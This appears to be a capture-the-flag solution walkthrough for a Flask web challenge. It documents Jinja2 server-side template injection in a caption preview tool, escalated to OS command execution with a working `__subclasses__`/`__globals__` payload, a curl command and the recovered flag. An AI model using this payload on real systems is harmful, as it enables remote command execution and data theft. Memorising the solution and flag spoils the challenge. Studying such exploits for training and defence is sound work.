# Solution Walkthrough — VICE SIGNAL 99.6: DEAD AIR

## Step 1 — The Silent Frequency

Visiting `/` shows a radio player stuck on "Signal unavailable. Retrying...".
Everything else on the site works: schedule, DJ message wall, etc.

Walking the nav bar turns up two less obvious pages:

- `/transmission/preview` — an "internal engineering tool" for previewing
  ticker captions.
- `/diagnostics` — a signal diagnostics / engineering log page.

`/diagnostics` is the key clue. It shows a log excerpt:

```
[23:00:02] caption-engine: rendering caption via /transmission/preview
[23:00:02] caption-engine: template render completed in 4ms
...
[23:00:04] note (engineer): preview tool renders raw caption text server-side,
           same engine used by the live ticker. remember -- unescaped tags
           pass straight into the template. do NOT paste untrusted captions
           into prod until this is patched.
[23:00:09] archive: transmission TX-0996-GHOSTWAVE written to disk, awaiting recovery
```

This tells us: the caption preview tool renders text through a *template
engine*, and an archived transmission exists on disk, not reachable over
the network normally.

## Step 2 — The Broken Broadcast

Go to `/transmission/preview` and submit a caption. The page claims to
support only "basic text styling" and says unrecognized tags are rejected.

Test for SSTI with a math probe:

```
{{ 7*7 }}
```

The ticker preview renders `49` instead of the literal text — confirming the
caption is passed into Flask's `render_template_string()` unescaped
(classic Jinja2 SSTI), not just HTML-escaped and displayed.

## Step 3 — Dead Air (exploitation)

With SSTI confirmed, escalate from expression evaluation to OS command
execution using a standard Jinja2 object-chain payload. Start by enumerating
loaded classes:

```
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

This application never imports `subprocess` directly, so there's no
`Popen` class loaded to grab directly. Instead, find any loaded class whose
`__init__` was defined in a module that itself imported `os`, by checking
each candidate class's `__init__.__globals__`:

```
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'os' in c.__init__.__globals__ %}{{ c.__module__ }}.{{ c.__name__ }}|{% endif %}
{% endfor %}
```

`jinja2.utils.Cycler` (loaded because the app itself uses Jinja2) is one
such class. Pull its module's `os` reference out of `__globals__` and call
`os.popen()` directly:

```
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if c.__name__ == 'Cycler' %}
    {{ c.__init__.__globals__['os'].popen('cat challenge/flag.txt').read() }}
  {% endif %}
{% endfor %}
```

Submitted as the `caption` form field to `POST /transmission/preview`, this
renders the contents of `challenge/flag.txt` directly into the ticker
preview output — recovering the hidden transmission:

```
ARC{dead_air_vice_signal_996_52bb5c9b44ebd859}
```

### Example curl

```bash
curl -s -X POST http://localhost:5000/transmission/preview \
  --data-urlencode "caption={% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__ == 'Cycler' %}{{ c.__init__.__globals__['os'].popen('cat challenge/flag.txt').read() }}{% endif %}{% endfor %}"
```

Look for `ARC{...}` in the rendered ticker output HTML.

## Flag

```
ARC{dead_air_vice_signal_996_52bb5c9b44ebd859}
```
